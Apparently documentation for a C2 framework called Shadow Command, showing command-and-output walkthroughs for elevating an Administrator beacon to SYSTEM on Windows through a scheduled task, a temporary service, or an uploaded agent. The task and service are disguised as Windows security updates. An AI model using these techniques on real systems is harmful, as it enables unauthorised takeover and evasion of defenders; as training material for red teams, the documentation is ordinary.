Privilege escalation in Shadow Command C2 demonstrates techniques for elevating from Administrator to SYSTEM privileges on Windows systems. This educational feature helps students understand Windows privilege boundaries and elevation techniques used in real-world scenarios.

## Windows Privilege Levels

### **Understanding Privilege Hierarchy**
```bash
# Windows privilege levels (lowest to highest):
👤 Standard User        # Limited system access
👑 Administrator       # High privileges, but UAC restrictions
⚡ SYSTEM             # Highest privileges, no restrictions
🖥️ Computer Account    # Machine-level authentication
```

## Privilege Escalation Methods

### **Method 1: Task Scheduler Elevation**

#### **Basic Task Scheduler Method**
```bash
# Command: getsystem
getsystem
[*] Attempting privilege escalation via Task Scheduler...
[*] Current user: TESTVM\admin (Administrator)
[*] Target privilege: NT AUTHORITY\SYSTEM

# Process:
[*] Creating scheduled task: WindowsSecurityUpdate_<random>
[*] Task principal: SYSTEM account with highest privileges
[*] Task action: Execute current beacon with SYSTEM context
[*] Task trigger: Immediate execution
[+] Scheduled task created successfully
[*] Starting task execution...
[+] Task executed - monitoring for SYSTEM beacon connection
[*] Cleaning up scheduled task...
[+] Task cleanup completed

# Result:
[+] New SYSTEM beacon should connect shortly
[*] Monitor beacon list for new SYSTEM connection
```

### **Method 2: Windows Service Elevation**

#### **Basic Service Method**
```bash
# Command: getsystem_service  
getsystem_service
[*] Attempting privilege escalation via Windows Service...
[*] Current privileges: Administrator
[*] Target: SYSTEM via service execution

# Process:
[*] Creating temporary Windows service: SecurityUpdateSvc_<random>
[*] Service configuration:
    Display Name: Windows Security Update Service
    Start Type: Manual
    Service Type: Own Process
    Account: LocalSystem (SYSTEM)
[+] Service created successfully
[*] Service configured to execute beacon with SYSTEM context
[*] Starting service...
[+] Service started successfully
[*] Monitoring for SYSTEM beacon connection...
[*] Stopping and removing service...
[+] Service cleanup completed
[+] SYSTEM beacon should connect shortly
```

### **Custom Agent Methods**
```bash
# Upload custom agent for elevation
getsystem_upload C:\Tools\custom_beacon.exe
[*] Attempting privilege escalation with custom agent...
[*] Agent path: C:\Tools\custom_beacon.exe
[*] Verifying agent file exists...
[+] Agent file verified: 2.5 MB

# Upload process:
[*] Uploading agent to SYSTEM-accessible location...
[*] Target path: C:\ProgramData\Microsoft\Windows\security_<random>.exe
[+] Agent upload completed successfully

# Task creation:
[*] Creating SYSTEM scheduled task...
[*] Task will execute uploaded agent with SYSTEM privileges
[+] Scheduled task configured for custom agent
[*] Executing task...
[+] Custom agent should establish SYSTEM connection
```

## Prerequisites & Requirements

### **Required Conditions**
```bash
# Prerequisites for successful privilege escalation:
✅ Current beacon must have Administrator privileges
✅ Target system must be Windows (7/8/10/11/Server)
✅ UAC can be enabled (methods work with UAC)
✅ Network connectivity for new beacon connection
✅ Sufficient disk space for temporary files
```

